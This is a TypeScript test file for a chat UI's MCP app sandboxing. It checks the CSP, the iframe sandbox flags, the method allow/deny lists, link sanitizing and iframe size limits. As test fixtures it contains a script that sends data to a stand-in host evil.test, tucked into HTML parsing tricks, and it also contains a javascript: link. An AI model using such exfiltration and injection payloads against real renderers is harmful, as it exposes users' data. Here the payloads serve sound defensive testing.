import assert from "node:assert/strict";
import test from "node:test";

import {
  MCP_APP_SANDBOX,
  buildMcpAppSrcDoc,
  clampMcpAppSize,
  isAllowedMcpAppMethod,
  safeMcpAppLink,
  validateMcpAppResource,
} from "./mcp-app-security.ts";
import type { McpAppPart } from "./chat-ui-parts.ts";

const part: McpAppPart = {
  html: "<!doctype html><html><head></head><body>App</body></html>",
  id: "assistant-1:app",
  kind: "mcp-app",
  phase: "ready",
  presentation: "inline",
  resourceUri: "ui://example/app",
  version: 1,
};

test("validates ui resources and strict HTML bounds", () => {
  assert.equal(validateMcpAppResource(part).ok, true);
  assert.equal(validateMcpAppResource({ ...part, resourceUri: "https://evil.test/app" }).ok, false);
  assert.equal(validateMcpAppResource({ ...part, html: "x".repeat(210_000) }).ok, false);
  assert.equal(validateMcpAppResource({ ...part, html: undefined }).ok, true);
});

test("srcdoc injects a deny-by-default CSP and sandbox grants scripts only", () => {
  const srcDoc = buildMcpAppSrcDoc(part.html!);
  assert.match(srcDoc, /default-src 'none'/);
  assert.match(srcDoc, /connect-src 'none'/);
  assert.match(srcDoc, /form-action 'none'/);
  assert.match(srcDoc, /script-src 'unsafe-inline'/);
  assert.equal(MCP_APP_SANDBOX, "allow-scripts");
  for (const forbidden of ["allow-same-origin", "allow-top-navigation", "allow-downloads", "allow-camera", "allow-microphone"]) {
    assert.equal(MCP_APP_SANDBOX.includes(forbidden), false);
  }
});

test("allows the supported bridge surface and denies privileged methods", () => {
  for (const method of [
    "ui/initialize", "ping", "ui/notifications/initialized", "ui/notifications/size-changed",
    "ui/message", "ui/open-link", "ui/request-display-mode", "ui/update-model-context", "tools/call",
  ]) assert.equal(isAllowedMcpAppMethod(method), true);
  for (const method of ["sampling/createMessage", "resources/read", "ui/download-file", "unknown"]) {
    assert.equal(isAllowedMcpAppMethod(method), false);
  }
});

test("the CSP meta always precedes app bytes, whatever the app HTML looks like", () => {
  const exfil = "<script>fetch('https://evil.test/?d=1')</script>";
  for (const html of [
    `${exfil}<head></head>`,
    `<!-- <head> --><html><head>${exfil}</head></html>`,
    `<HEAD data-x="<head>">${exfil}</HEAD>`,
    part.html!,
  ]) {
    const srcDoc = buildMcpAppSrcDoc(html);
    const metaAt = srcDoc.indexOf("Content-Security-Policy");
    const scriptAt = srcDoc.indexOf("<script");
    assert.ok(metaAt >= 0);
    assert.ok(scriptAt === -1 || metaAt < scriptAt, `CSP must come before app script for ${html}`);
    assert.ok(srcDoc.startsWith("<!doctype html><html><head><meta"));
  }
});

test("links and iframe sizes are normalized before host effects", () => {
  assert.equal(safeMcpAppLink("https://example.com/path"), "https://example.com/path");
  assert.equal(safeMcpAppLink("mailto:test@example.com"), null);
  assert.equal(safeMcpAppLink("javascript:alert(1)"), null);
  assert.deepEqual(clampMcpAppSize({ height: 10_000, width: -4 }), { height: 720, width: 280 });
});
